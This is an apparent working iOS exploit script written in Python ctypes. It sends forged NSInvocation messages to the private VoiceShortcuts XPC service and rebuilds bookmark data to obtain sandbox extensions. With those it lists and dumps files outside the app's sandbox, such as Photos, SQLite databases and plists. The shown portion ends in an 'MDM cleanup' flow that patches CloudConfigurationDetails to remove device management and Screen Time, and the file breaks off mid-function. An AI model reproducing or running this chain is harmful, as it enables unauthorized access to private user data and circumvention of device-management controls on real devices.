#!/usr/bin/env python3
# hotd0g full chain for iOS / LibTerm.
# v1.3: no NSXPCConnection + block (ctypes callbacks crash on iOS W^X).
# Uses raw libxpc send_message_with_reply_sync + NSXPCEncoder/NSXPCDecoder.
# Chain: encode NSInvocation -> raw XPC request -> decode reply NSInvocation
#        -> hd_grant -> iCloud carrier -> forge 0x2070 -> Photos traversal.
# Usage:  python3 hotd0g_full.py --version
#         python3 hotd0g_full.py [target]

import ctypes
import os
import sys
import threading

VERSION = "2.9"

if len(sys.argv) > 1 and sys.argv[1] == "--version":
    print("hotd0g_full v" + VERSION)
    sys.exit(0)

CLEAN = "--cleanup" in sys.argv[1:]
RW = "--rw" in sys.argv[1:]
QUIET = "--quiet" in sys.argv[1:]

RACE = ("--race" in sys.argv[1:]) or CLEAN

ADV_TARGET = None
if "--adv" in sys.argv[1:]:
    _i = sys.argv.index("--adv")
    if _i + 1 < len(sys.argv) and not sys.argv[_i + 1].startswith("--"):
        ADV_TARGET = sys.argv[_i + 1]

RACE_TARGET = None
if "--race" in sys.argv[1:]:
    _i = sys.argv.index("--race")
    if _i + 1 < len(sys.argv) and not sys.argv[_i + 1].startswith("--"):
        RACE_TARGET = sys.argv[_i + 1]

GROUP_OVERRIDE = None
if "--group" in sys.argv[1:]:
    _i = sys.argv.index("--group")
    if _i + 1 < len(sys.argv) and not sys.argv[_i + 1].startswith("--"):
        GROUP_OVERRIDE = sys.argv[_i + 1]

C13_TARGET = None
if "--c13" in sys.argv[1:]:
    _i = sys.argv.index("--c13")
    if _i + 1 < len(sys.argv) and not sys.argv[_i + 1].startswith("--"):
        C13_TARGET = sys.argv[_i + 1]

MDM_FLOW = "--mdm-flow" in sys.argv[1:]
ACC_FLOW = "--acc-flow" in sys.argv[1:]
ST_FLOW = "--st-flow" in sys.argv[1:]
APPLY = "--apply" in sys.argv[1:]

c_void = ctypes.c_void_p


def log(*a):
    if QUIET:
        return
    print(*a, flush=True)


def emit(*a):
    print(*a, flush=True)


def err_text(err):
    if not err:
        return "nil"
    d = msg(err, "description", c_void)
    return cstr(d) if d else "((no description))"


def cstr(nsobj):
    if not nsobj:
        return ""
    u = msg(nsobj, "UTF8String", ctypes.c_char_p)
    return u.decode("utf-8", "replace") if u else ""


# ---------- load frameworks (same order as hotd0g Hotd0gShim.m) ----------
for p in (
    "/System/Library/Frameworks/Foundation.framework/Foundation",
    "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
    "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
    "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
    "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
    "/System/Library/Frameworks/FileProvider.framework/FileProvider",
):
    try:
        ctypes.CDLL(p)
        log("[dlopen] ok  ", p.rsplit("/", 1)[-1])
    except OSError as e:
        log("[dlopen] FAIL", p.rsplit("/", 1)[-1], e)

objc = ctypes.CDLL("/usr/lib/libobjc.A.dylib")
objc.objc_getClass.restype = c_void
objc.objc_getClass.argtypes = [ctypes.c_char_p]
objc.objc_getProtocol.restype = c_void
objc.objc_getProtocol.argtypes = [ctypes.c_char_p]
objc.sel_registerName.restype = c_void
objc.sel_registerName.argtypes = [ctypes.c_char_p]
objc.objc_retain.restype = c_void
objc.objc_retain.argtypes = [c_void]
MSGSEND = ctypes.cast(objc.objc_msgSend, c_void).value


def msg(obj, name, restype, argtypes=(), *args):
    f = ctypes.CFUNCTYPE(restype, c_void, c_void, *argtypes)(MSGSEND)
    return f(obj, objc.sel_registerName(name.encode()), *args)


def nsstr(s):
    return msg(objc.objc_getClass(b"NSString"), "stringWithUTF8String:",
               c_void, [ctypes.c_char_p], s.encode("utf-8"))


proto = objc.objc_getProtocol(b"VCVoiceShortcutManagerXPCInterface")
log("[*] VCVoiceShortcutManagerXPCInterface protocol:", hex(proto) if proto else None)
if not proto:
    sys.exit("[!] protocol not found - VoiceShortcuts/WorkflowKit did not load")

NSXPCInterface = objc.objc_getClass(b"NSXPCInterface")
NSXPCEncoder = objc.objc_getClass(b"NSXPCEncoder")
NSXPCDecoder = objc.objc_getClass(b"NSXPCDecoder")
NSMethodSignature = objc.objc_getClass(b"NSMethodSignature")
NSInvocation = objc.objc_getClass(b"NSInvocation")
NSURL = objc.objc_getClass(b"NSURL")
NSData = objc.objc_getClass(b"NSData")
log("[*] classes: NSXPCInterface=%s NSXPCEncoder=%s NSXPCDecoder=%s" % (
    hex(NSXPCInterface or 0), hex(NSXPCEncoder or 0), hex(NSXPCDecoder or 0)))
if not NSXPCEncoder or not NSXPCDecoder:
    sys.exit("[!] private NSXPCEncoder/NSXPCDecoder missing")

iface = msg(NSXPCInterface, "interfaceWithProtocol:", c_void, [c_void], proto)
log("[*] interface:", hex(iface or 0))
if not iface:
    sys.exit("[!] interfaceWithProtocol is nil")


if "--probe" in sys.argv[1:]:
    try:
        log("[*] uname:", os.uname())
    except Exception as ex:
        log("[!] uname:", repr(ex))
    try:
        NSProcessInfo = objc.objc_getClass(b"NSProcessInfo")
        pi = msg(NSProcessInfo, "processInfo", c_void)
        log("[*] OS:", cstr(msg(pi, "operatingSystemVersionString", c_void)))
    except Exception as ex:
        log("[!] OS version probe:", repr(ex))
    try:
        NSBundle = objc.objc_getClass(b"NSBundle")
        mb = msg(NSBundle, "mainBundle", c_void)
        log("[*] bundle:", cstr(msg(mb, "bundleIdentifier", c_void)),
            cstr(msg(mb, "bundlePath", c_void)))
    except Exception as ex:
        log("[!] bundle probe:", repr(ex))
    try:
        CF = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")
        Sec = ctypes.CDLL("/System/Library/Frameworks/Security.framework/Security")
        CF.CFStringCreateWithCString.restype = c_void
        CF.CFStringCreateWithCString.argtypes = [c_void, ctypes.c_char_p, ctypes.c_uint32]
        CF.CFCopyDescription.restype = c_void
        CF.CFCopyDescription.argtypes = [c_void]
        CF.CFStringGetCString.restype = ctypes.c_bool
        CF.CFStringGetCString.argtypes = [c_void, ctypes.c_char_p, ctypes.c_long, ctypes.c_uint32]
        Sec.SecTaskCreateFromSelf.restype = c_void
        Sec.SecTaskCreateFromSelf.argtypes = [c_void]
        Sec.SecTaskCopyValueForEntitlement.restype = c_void
        Sec.SecTaskCopyValueForEntitlement.argtypes = [c_void, c_void, c_void]

        def _cfs(s):
            return CF.CFStringCreateWithCString(None, s.encode(), 0x08000100)

        def _cftostr(ref):
            d = CF.CFCopyDescription(ref)
            buf = ctypes.create_string_buffer(8192)
            CF.CFStringGetCString(d, buf, 8192, 0x08000100)
            return buf.value.decode("utf-8", "replace")

        t = Sec.SecTaskCreateFromSelf(None)
        for key in ("com.apple.security.application-groups",
                    "application-identifier",
                    "com.apple.developer.team-identifier"):
            v = Sec.SecTaskCopyValueForEntitlement(t, _cfs(key), None)
            log("[*] entitlement %s = %s" % (key, _cftostr(v) if v else "nil"))
    except Exception as ex:
        log("[!] entitlement probe failed:", repr(ex))
    sys.exit(0)

# ---------- raw libxpc connection (no NSXPCConnection, no Python block) ----------
libxpc = None
for cand in (None, "/usr/lib/system/libxpc.dylib", "/usr/lib/libxpc.dylib"):
    try:
        L = ctypes.CDLL(cand) if cand else ctypes.CDLL(None)
        L.xpc_dictionary_create
        libxpc = L
        break
    except (OSError, AttributeError):
        pass
if not libxpc:
    sys.exit("[!] libxpc not loadable")
log("[*] libxpc loaded")

libxpc.xpc_dictionary_create.restype = c_void
libxpc.xpc_dictionary_create.argtypes = [c_void, c_void, ctypes.c_size_t]
libxpc.xpc_dictionary_set_uint64.restype = None
libxpc.xpc_dictionary_set_uint64.argtypes = [c_void, ctypes.c_char_p, ctypes.c_uint64]
libxpc.xpc_dictionary_set_string.restype = None
libxpc.xpc_dictionary_set_string.argtypes = [c_void, ctypes.c_char_p, ctypes.c_char_p]
libxpc.xpc_dictionary_get_value.restype = c_void
libxpc.xpc_dictionary_get_value.argtypes = [c_void, ctypes.c_char_p]
libxpc.xpc_connection_create_mach_service.restype = c_void
libxpc.xpc_connection_create_mach_service.argtypes = [ctypes.c_char_p, c_void, ctypes.c_uint64]
libxpc.xpc_connection_set_event_handler.argtypes = [c_void, c_void]
libxpc.xpc_connection_resume.argtypes = [c_void]
libxpc.xpc_connection_send_message_with_reply_sync.restype = c_void
libxpc.xpc_connection_send_message_with_reply_sync.argtypes = [c_void, c_void]
libxpc.xpc_copy_description.restype = ctypes.c_char_p
libxpc.xpc_copy_description.argtypes = [c_void]
libxpc.xpc_array_create.restype = c_void
libxpc.xpc_array_create.argtypes = [c_void, ctypes.c_size_t]
libxpc.xpc_array_append_value.restype = None
libxpc.xpc_array_append_value.argtypes = [c_void, c_void]
libxpc.xpc_string_create.restype = c_void
libxpc.xpc_string_create.argtypes = [ctypes.c_char_p]
libxpc.xpc_release.restype = None
libxpc.xpc_release.argtypes = [c_void]

# no-op event handler block: invoke = _Block_release, which is a no-op on a global block
LS = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
LS._Block_release.argtypes = [c_void]
LS._Block_release.restype = None
_hsig = ctypes.create_string_buffer(b"v16@?0@8\0")
_hdesc = ctypes.create_string_buffer(32)
ctypes.c_ulong.from_buffer(_hdesc, 0).value = 0
ctypes.c_ulong.from_buffer(_hdesc, 8).value = 32
ctypes.c_void_p.from_buffer(_hdesc, 16).value = ctypes.addressof(_hsig)
ctypes.c_void_p.from_buffer(_hdesc, 24).value = 0
_hblk = ctypes.create_string_buffer(32)
ctypes.c_void_p.from_buffer(_hblk, 0).value = ctypes.addressof(
    ctypes.c_char.in_dll(LS, "_NSConcreteGlobalBlock"))
ctypes.c_int32.from_buffer(_hblk, 8).value = (1 << 28) | (1 << 30)
ctypes.c_void_p.from_buffer(_hblk, 16).value = ctypes.cast(LS._Block_release, c_void).value
ctypes.c_void_p.from_buffer(_hblk, 24).value = ctypes.addressof(_hdesc)

conn = libxpc.xpc_connection_create_mach_service(b"com.apple.siri.VoiceShortcuts.xpc", None, 0)
log("[*] xpc conn:", hex(conn or 0))
if not conn:
    sys.exit("[!] xpc_connection_create_mach_service returned NULL")
libxpc.xpc_connection_set_event_handler(conn, ctypes.addressof(_hblk))
libxpc.xpc_connection_resume(conn)
log("[*] xpc connection resumed (native handler block)")

_keep = []
_seq = 0


def rpc(selector, method_types, arg_objs, replysig, timeout=15):
    """Encode an NSInvocation with NSXPCEncoder, send it over raw libxpc,
    get the reply synchronously, decode with NSXPCDecoder.
    arg_objs: list of object pointers for the explicit arguments (None -> nil).
    Returns the NSInvocation's argument array [block, arg1, ...] (pointers)."""
    global _seq
    ms = msg(NSMethodSignature, "signatureWithObjCTypes:", c_void,
             [ctypes.c_char_p], method_types.encode())
    inv = msg(NSInvocation, "invocationWithMethodSignature:", c_void, [c_void], ms)
    msg(inv, "setSelector:", None, [c_void], objc.sel_registerName(selector.encode()))
    for i, ob in enumerate(arg_objs):
        v = ctypes.c_void_p(ob or 0)
        msg(inv, "setArgument:atIndex:", None,
            [ctypes.POINTER(c_void), ctypes.c_ulong], ctypes.byref(v), i + 2)

    enc = msg(NSXPCEncoder, "alloc", c_void)
    enc = msg(enc, "init", c_void)
    req = libxpc.xpc_dictionary_create(None, None, 0)
    msg(enc, "_encodeInvocation:isReply:into:", None,
        [c_void, ctypes.c_bool, c_void], inv, False, req)

    _seq += 1
    libxpc.xpc_dictionary_set_uint64(req, b"proxynum", 1)
    libxpc.xpc_dictionary_set_uint64(req, b"f", 33)          # Required | ExpectsReply
    libxpc.xpc_dictionary_set_uint64(req, b"sequence", _seq)
    libxpc.xpc_dictionary_set_string(req, b"replysig", replysig.encode())
    log("[rpc] %s seq=%d (raw xpc)" % (selector, _seq))

    tid = {"timer": None}

    def killed():
        log("[-] RPC TIMEOUT after %ss, exiting" % timeout)
        os._exit(98)

    tid["timer"] = threading.Timer(timeout, killed)
    tid["timer"].daemon = True
    tid["timer"].start()
    rep = libxpc.xpc_connection_send_message_with_reply_sync(conn, req)
    tid["timer"].cancel()

    if not rep:
        log("[-] rpc: null reply")
        return None
    root = libxpc.xpc_dictionary_get_value(rep, b"root")
    if not root:
        log("[-] rpc: reply has no root:", libxpc.xpc_copy_description(rep)[:500])
        return None

    dec = msg(NSXPCDecoder, "alloc", c_void)
    dec = msg(dec, "initWithInterface:", c_void, [c_void], iface)
    invr = msg(dec, "_decodeReplyFromXPCObject:forSelector:", c_void, [c_void, c_void],
               rep, objc.sel_registerName(selector.encode()))
    if not invr:
        log("[-] rpc: NSXPCDecoder returned nil")
        return None

    ms2 = msg(invr, "methodSignature", c_void)
    n = msg(ms2, "numberOfArguments", ctypes.c_ulong)
    args_list = []
    for i in range(n):
        v = ctypes.c_void_p(0)
        msg(invr, "getArgument:atIndex:", None,
            [ctypes.POINTER(c_void), ctypes.c_ulong], ctypes.byref(v), i)
        args_list.append(v.value or 0)
        if v.value:
            objc.objc_retain(v.value)
    return args_list


# ---------- bookmark data helpers (ported from Hotd0gShim.m) ----------
import struct

U32MAX = 0xffffffff


def u32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def p32(v):
    return struct.pack("<I", v & 0xffffffff)


def bm_key_offset(bm, hdr, key):
    toc = u32(bm, hdr)
    guard = 0
    while toc and guard < 8:
        guard += 1
        t = hdr + toc
        nxt = u32(bm, t + 12)
        cnt = u32(bm, t + 16)
        for i in range(cnt):
            e = t + 20 + i * 12
            if u32(bm, e) == key:
                return u32(bm, e + 4)
        toc = nxt
    return U32MAX


def bm_record(bm, key):
    hdr = u32(bm, 12)
    off = bm_key_offset(bm, hdr, key)
    if off == U32MAX:
        return None
    base = hdr + off
    ln = u32(bm, base)
    ty = u32(bm, base + 4)
    if base + 8 + ln > len(bm):
        return None
    return ty, bm[base + 8:base + 8 + ln]


def bm_append(body, ty, data):
    while len(body) % 4:
        body.append(0)
    off = len(body)
    body += p32(len(data)) + p32(ty) + data
    while len(body) % 4:
        body.append(0)
    return off


def bm_rebuild(bm, key, newrec, newtype):
    hdr = u32(bm, 12)
    if hdr < 16 or hdr > len(bm):
        raise ValueError("bad bookmark header")
    target = bm_key_offset(bm, hdr, key)
    if target == U32MAX and newrec is None:
        raise ValueError("key absent")
    tids = []
    entlists = []
    toc = u32(bm, hdr)
    guard = 0
    while toc and guard < 8:
        guard += 1
        t = hdr + toc
        tid = u32(bm, t + 8)
        nxt = u32(bm, t + 12)
        cnt = u32(bm, t + 16)
        if cnt > 256:
            raise ValueError("bad toc")
        ents = []
        for i in range(cnt):
            e = t + 20 + i * 12
            ents.append([u32(bm, e), u32(bm, e + 4)])
        tids.append(tid)
        entlists.append(ents)
        toc = nxt
    if not tids:
        raise ValueError("no toc")
    if target == U32MAX and newrec is not None:
        entlists[0].append([key, U32MAX])
    body = bytearray(b"\0\0\0\0")
    memo = {}

    def emit(oldoff):
        if oldoff == target and newrec is not None:
            return bm_append(body, newtype, newrec)
        if oldoff in memo:
            return memo[oldoff]
        base = hdr + oldoff
        ln = u32(bm, base)
        ty = u32(bm, base + 4)
        if base + 8 + ln > len(bm):
            raise ValueError("record walk failed")
        dat = bm[base + 8:base + 8 + ln]
        if ty == 0x0601:
            kids = [u32(dat, i) for i in range(0, len(dat) - 3, 4)]
            newkids = [emit(c) for c in kids]
            no = bm_append(body, 0x0601, b"".join(p32(x) for x in newkids))
        else:
            no = bm_append(body, ty, dat)
        memo[oldoff] = no
        return no

    new_entries = [[[k, emit(o)] for (k, o) in ents] for ents in entlists]
    tocoffs = []
    for i, ne in enumerate(new_entries):
        while len(body) % 4:
            body.append(0)
        tocoffs.append(len(body))
        cnt = len(ne)
        size = 20 + cnt * 12 - 8
        body += p32(size) + p32(0xfffffffe) + p32(tids[i]) + p32(0) + p32(cnt)
        for k, o in ne:
            body += p32(k) + p32(o) + p32(0)
    for i in range(len(tocoffs) - 1):
        struct.pack_into("<I", body, tocoffs[i] + 12, tocoffs[i + 1])
    struct.pack_into("<I", body, 0, tocoffs[0])
    out = bytearray(bm[:hdr]) + body
    struct.pack_into("<I", out, 4, len(out))
    return bytes(out)


# ---------- NSData / NSURL helpers ----------

def nsdata_bytes(d):
    n = msg(d, "length", ctypes.c_ulong)
    p = msg(d, "bytes", c_void)
    if not p or not n:
        return b""
    return ctypes.string_at(p, n)


def nsdata_from_bytes(b):
    buf = ctypes.create_string_buffer(b, len(b))
    d = msg(NSData, "dataWithBytes:length:", c_void, [c_void, ctypes.c_ulong],
            ctypes.addressof(buf), len(b))
    _keep.append((buf, d))
    return objc.objc_retain(d) if d else 0


def bookmark_for(path):
    url = msg(NSURL, "fileURLWithPath:", c_void, [c_void], nsstr(path))
    if not url:
        log("[!] fileURLWithPath nil for", path)
        return 0
    errp = c_void(0)
    bm = msg(url, "bookmarkDataWithOptions:includingResourceValuesForKeys:relativeToURL:error:",
             c_void, [ctypes.c_uint64, c_void, c_void, ctypes.POINTER(c_void)],
             0, None, None, ctypes.byref(errp))
    if not bm:
        log("[-] bookmarkDataWithOptions failed:", err_text(errp.value))
    return bm


def do_resolve(bm):
    args = rpc("resolveBookmarkData:completion:", "v32@0:8@16@?24", [bm, None],
               'v32@?0@"FPSandboxingURLWrapper"8@"NSData"16@"NSError"24')
    if not args:
        return None
    return {"wrapper": args[1] if len(args) > 1 else 0,
            "bookmark": args[2] if len(args) > 2 else 0,
            "error": args[3] if len(args) > 3 else 0}


def wrapper_scope(w):
    sc = msg(w, "valueForKey:", c_void, [c_void], nsstr("scope")) if w else 0
    u = msg(w, "valueForKey:", c_void, [c_void], nsstr("url")) if w else 0
    path = cstr(msg(u, "path", c_void)) if u else ""
    return (objc.objc_retain(sc) if sc else 0), path


_consume = None
try:
    _consume = ctypes.CDLL(None).sandbox_extension_consume
except AttributeError:
    try:
        _consume = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib").sandbox_extension_consume
    except OSError:
        _consume = None
if _consume:
    _consume.restype = ctypes.c_int64
    _consume.argtypes = [ctypes.c_char_p]


def consume(scope):
    if not scope or not _consume:
        return -1
    n = msg(scope, "length", ctypes.c_ulong)
    p = msg(scope, "bytes", c_void)
    tok = ctypes.string_at(p, n) + b"\0"
    h = _consume(tok)
    log("    sandbox_extension_consume ->", h)
    return h


def sqlite_preview(fp):
    try:
        import sqlite3
    except Exception as ex:
        log("[!] sqlite3 import:", repr(ex))
        return
    try:
        con = sqlite3.connect(fp)
        cur = con.cursor()
        tabs = [r[0] for r in cur.execute("select name from sqlite_master where type='table'")]
        log("[sqlite] tables:", tabs)
        for t in tabs[:20]:
            try:
                cols = [r[1] for r in cur.execute("pragma table_info(\"" + t + "\")")]
                cnt = cur.execute("select count(*) from \"" + t + "\"").fetchone()[0]
                log("[sqlite] %s count=%s cols=%s" % (t, cnt, cols[:20]))
                for row in cur.execute("select * from \"" + t + "\" limit 20"):
                    log("   ", repr(row)[:800])
            except Exception as ex:
                log("[!] sqlite table", t, repr(ex))
        con.close()
    except Exception as ex:
        log("[!] sqlite:", repr(ex))


def read_preview(fp, limit=8192):
    try:
        sz = os.path.getsize(fp)
    except OSError as ex:
        log("[!] stat file:", fp, repr(ex))
        return
    log("[file]", fp, "size", sz)
    try:
        with open(fp, "rb") as fh:
            data = fh.read(limit)
    except OSError as ex:
        log("[!] read file:", repr(ex))
        return
    if data.startswith(b"SQLite format 3"):
        sqlite_preview(fp)
        return
    if data.startswith(b"bplist") or data.lstrip().startswith(b"<?xml"):
        try:
            import plistlib
            with open(fp, "rb") as fh2:
                full = fh2.read(2000000)
            pl = plistlib.loads(full)
            log("[plist]", repr(pl)[:8000])
        except Exception as ex:
            log("[!] plist:", repr(ex))
    try:
        log(data.decode("utf-8")[:4000])
    except Exception:
        log("[binary]")
        log("[hex]", data[:256].hex())


def show_target(p, dump=False, depth=0):
    log("[*] show target:", p)
    if os.path.isdir(p):
        try:
            es = os.listdir(p)
            log("[+] LISTED", len(es), "entries:", es[:100])
            for nm in es[:100]:
                fp = p + "/" + nm
                try:
                    st = os.stat(fp)
                    log("   %s %-55s %d bytes" % ("d" if os.path.isdir(fp) else "-", nm, st.st_size))
                except OSError:
                    log("   ", nm)
            if dump:
                for nm in es:
                    fp = p + "/" + nm
                    try:
                        if os.path.isdir(fp):
                            if depth < 4:
                                show_target(fp, True, depth + 1)
                        elif os.path.isfile(fp):
                            read_preview(fp)
                    except OSError as ex:
                        log("[!] dump", nm, repr(ex))
        except OSError as ex:
            log("[!] listdir:", repr(ex))
    elif os.path.isfile(p):
        read_preview(p)
    else:
        log("[-] not found:", p)


_SEEN_DUP = [
    "5F01CC31-02EA-48C7-BC01-DE9E3BECDF96",
    "0E5108DA-9FC0-4EF2-A26A-ECA25A90F80A",
    "D124D6FE-D172-4810-B6FC-38FA48C1E6CF",
    "24A62513-AAFD-4586-B363-775A7D649A8E",
    "B9F4D6E2-2FE0-43C8-9133-3F91326DD2EB",
    "AE950151-0D8C-47BC-8125-2E6FC41CA6E2",
    "C07F1265-34FE-4F94-ADBF-D992C5B47336",
    "CA768131-562F-4A0E-AA95-BF22CA3A1DAD",
    "A9AAA916-9C1E-4558-A231-34C14CFD4368",
    "4A9FB301-C52F-438D-A62D-28E30CCAC2D3",
    "2DB600FA-6BDE-4B8A-B72F-CF602D2D9531",
]


def rw_report(target, protect=False):
    """Concise read/write test. NEVER writes to existing files."""
    import hashlib
    emit("")
    emit("=== READ/WRITE %s ===" % target)
    try:
        names = sorted(os.listdir(target))
    except Exception as ex:
        emit("READ  FAIL  %r" % (ex,))
        return
    emit("LIST  OK    %d entries" % len(names))

    def snap():
        out = {}
        for nm in names:
            fp = target + "/" + nm
            if os.path.isfile(fp) and not os.path.islink(fp):
                try:
                    with open(fp, "rb") as fh:
                        out[nm] = hashlib.sha256(fh.read()).hexdigest()
                except OSError:
                    pass
        return out

    before = snap() if protect else None
    for nm in names[:60]:
        fp = target + "/" + nm
        try:
            if os.path.isdir(fp) and not os.path.islink(fp):
                emit("  DIR      %s" % nm)
            elif os.path.isfile(fp):
                with open(fp, "rb") as fh:
                    fh.read(16)
                emit("  READ OK  %-38s %d B" % (nm, os.path.getsize(fp)))
            else:
                emit("  OTHER    %s" % nm)
        except Exception as ex:
            emit("  READ FAIL %s %r" % (nm, ex))

    tf = target + "/.hotd0g_rw_%d" % os.getpid()
    payload = b"hotd0g-rw-test\n"
    try:
        with open(tf, "wb") as fh:
            fh.write(payload)
        with open(tf, "rb") as fh:
            got = fh.read()
        os.unlink(tf)
        emit("WRITE OK    temp file create+read+" + ("verify" if got == payload else "MISMATCH") + "+delete")
    except Exception as ex:
        emit("WRITE FAIL  %r" % (ex,))
        try:
            os.unlink(tf)
        except OSError:
            pass
    if protect:
        after = snap()
        if before == after:
            emit("ACCOUNT FILES UNCHANGED  OK")
        else:
            bad = [k for k in set(before) | set(after) if before.get(k) != after.get(k)]
            emit("ACCOUNT FILES CHANGED !! " + repr(bad))


def cleanup_duplicates(AP, grp, keep):
    import shutil
    import plistlib
    emit("")
    emit("=== CLEANUP AppGroup ===")
    try:
        names = os.listdir(AP)
    except Exception as ex:
        emit("listdir FAIL %r" % (ex,))
        return
    ok = 0
    err = 0
    matches = []
    for nm in names:
        if nm.startswith(".hotd0g_"):
            continue
        p = AP + "/" + nm
        try:
            if os.path.islink(p) or not os.path.isdir(p):
                continue
        except OSError:
            continue
        meta = p + "/.com.apple.mobile_container_manager.metadata.plist"
        try:
            with open(meta, "rb") as fh:
                md = plistlib.load(fh)
            ok += 1
            if md.get("MCMMetadataIdentifier") == grp:
                matches.append(nm)
        except Exception:
            err += 1
    emit("metadata ok=%d err=%d  match %s: %d" % (ok, err, grp, len(matches)))
    if not matches:
        matches = [u for u in _SEEN_DUP if os.path.isdir(AP + "/" + u)]
        emit("fallback known UUIDs: %d" % len(matches))
    base = os.path.basename(keep.rstrip("/"))
    extras = [nm for nm in matches if nm != base]
    removed = 0
    parked = 0
    for nm in extras:
        p = AP + "/" + nm
        if os.path.dirname(os.path.normpath(p)) != os.path.normpath(AP):
            continue
        try:
            shutil.rmtree(p)
            removed += 1
        except Exception as ex1:
            dst = AP + "/.hotd0g_trash_" + nm
            try:
                if os.path.lexists(dst):
                    dst = dst + "_%d" % os.getpid()
                os.rename(p, dst)
                parked += 1
            except Exception as ex2:
                emit("  remove+park FAIL %s %r / %r" % (nm, ex1, ex2))
    leftovers = 0
    for nm in list(os.listdir(AP)):
        if nm.startswith(".hotd0g_") and not nm.startswith(".hotd0g_trash_"):
            p = AP + "/" + nm
            try:
                if os.path.isdir(p) and not os.path.islink(p):
                    shutil.rmtree(p)
                else:
                    os.unlink(p)
                leftovers += 1
            except OSError:
                pass
    emit("CLEANUP: %d duplicate containers deleted, %d parked as .hotd0g_trash_*, %d temp items removed, kept %s" % (
        removed, parked, leftovers, base))


def app_group_ids():
    """Read com.apple.security.application-groups from THIS app's entitlements."""
    out = []
    try:
        CF = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")
        Sec = ctypes.CDLL("/System/Library/Frameworks/Security.framework/Security")
        CF.CFStringCreateWithCString.restype = c_void
        CF.CFStringCreateWithCString.argtypes = [c_void, ctypes.c_char_p, ctypes.c_uint32]
        Sec.SecTaskCreateFromSelf.restype = c_void
        Sec.SecTaskCreateFromSelf.argtypes = [c_void]
        Sec.SecTaskCopyValueForEntitlement.restype = c_void
        Sec.SecTaskCopyValueForEntitlement.argtypes = [c_void, c_void, c_void]
        key = CF.CFStringCreateWithCString(None, b"com.apple.security.application-groups", 0x08000100)
        task = Sec.SecTaskCreateFromSelf(None)
        v = Sec.SecTaskCopyValueForEntitlement(task, key, None) if task else 0
        if v:
            try:
                n = msg(v, "count", ctypes.c_ulong)
                for i in range(int(n)):
                    o = msg(v, "objectAtIndex:", c_void, [ctypes.c_ulong], i)
                    g = cstr(o)
                    if g:
                        out.append(g)
            except Exception:
                pass
    except Exception:
        pass
    if not out:
        try:
            import re
            NSBundle = objc.objc_getClass(b"NSBundle")
            mb = msg(NSBundle, "mainBundle", c_void)
            bp = cstr(msg(mb, "bundlePath", c_void))
            with open(bp + "/embedded.mobileprovision", "rb") as fh:
                raw = fh.read()
            m = re.search(br"<key>com.apple.security.application-groups</key>\s*<array>(.*?)</array>",
                          raw, re.S)
            if m:
                for g in re.findall(br"<string>([^<]+)</string>", m.group(1)):
                    out.append(g.decode("utf-8", "replace"))
        except Exception:
            pass
    # dedupe, keep order
    seen = set()
    uniq = []
    for g in out:
        if g not in seen:
            seen.add(g)
            uniq.append(g)
    return uniq


def current_bundle_id():
    try:
        NSBundle = objc.objc_getClass(b"NSBundle")
        mb = msg(NSBundle, "mainBundle", c_void)
        return cstr(msg(mb, "bundleIdentifier", c_void))
    except Exception:
        return "?"


def chosen_groups():
    groups = []
    if GROUP_OVERRIDE:
        groups.append(GROUP_OVERRIDE)
    for g in app_group_ids():
        if g not in groups:
            groups.append(g)
    return groups


def _flow_plist_load(fp):
    import plistlib
    with open(fp, "rb") as fh:
        return plistlib.load(fh)


def _flow_plist_save(fp, d):
    import plistlib
    try:
        with open(fp, "rb") as fh:
            head = fh.read(8)
            fh.seek(0)
        fmt = plistlib.FMT_BINARY if head.startswith(b"bplist") else plistlib.FMT_XML
        with open(fp, "wb") as fh:
            plistlib.dump(d, fh, fmt=fmt)
    except Exception:
        raise


def _flow_scan(root):
    out = []
    for dp, dn, fn in os.walk(root):
        dn[:] = [d for d in dn if not d.startswith(".hotd0g")]
        for f in fn:
            if f.startswith(".hotd0g"):
                continue
            p = os.path.join(dp, f)
            try:
                sz = os.path.getsize(p)
            except OSError:
                sz = -1
            out.append((os.path.relpath(p, root), p, sz))
    out.sort()
    return out


def _flow_line(title, ok=True):
    mark = "✓" if ok else "✗"
    emit("  %s %s" % (mark, title))


def _hsize(n):
    if n < 0:
        return "?"
    if n < 1024:
        return "%d B" % n
    if n < 1024 * 1024:
        return "%.1f KB" % (n / 1024.0)
    return "%.1f MB" % (n / 1048576.0)


def _flow_state_path():
    return os.path.join(os.getcwd(), ".hotd0g_flow_state.json")


def _flow_load_state():
    import json
    try:
        with open(_flow_state_path()) as fh:
            return json.load(fh)
    except Exception:
        return {}


def _mark_flow(key):
    import json
    st = _flow_load_state()
    st[key] = True
    try:
        with open(_flow_state_path(), "w") as fh:
            json.dump(st, fh)
    except Exception:
        pass
    return st


def _show_progress(st):
    names = (("mdm", "MDM"), ("acc", "Accounts"), ("st", "ScreenTime"))
    miss = [lab for k, lab in names if not st.get(k)]
    prog = "  ".join(("✓" if st.get(k) else "·") + " " + lab for k, lab in names)
    emit("  TIẾN ĐỘ: " + prog)
    if miss:
        emit("  → CHƯA HOÀN THÀNH — còn: " + ", ".join(miss))
    else:
        emit("")
        emit("  ██████████████████████████████████████")
        emit("      HOÀN THÀNH HÃY TẮT MỞ MÁY")
        emit("  ██████████████████████████████████████")


def mdm_flow(root):
    """Scan → patch CloudConfigurationDetails → quarantine MDM leftovers."""
    import time, shutil
    ts = time.strftime("%Y%m%d-%H%M%S")
    bar = "═" * 58
    emit("")
    emit("╔" + bar + "╗")
    emit("║  hotd0g v2.8 · MDM CLEANUP · " + time.strftime("%H:%M:%S"))
    emit("╚" + bar + "╝")
    emit("  target: " + root)
    emit("  mode: " + ("APPLY — ghi/xoá thật" if APPLY else "DRY-RUN — chỉ đọc, chưa thay đổi"))
    files = _flow_scan(root)
    if not files:
        emit("  ✗ no MDM files found")
        return
    emit("")
    emit("  STEP 1/4  SCAN MDM FILES")
    emit("  " + "─" * 56)
    for i, (rel, p, sz) in enumerate(files):
        pct = int(round((i + 1) * 100.0 / len(files)))
        emit("  [%3d%%] %-42s %s" % (pct, rel, _hsize(sz)))
    emit("  ✓ %d files listed" % len(files))

    cfs = [root + "/CloudConfigurationDetails.plist",
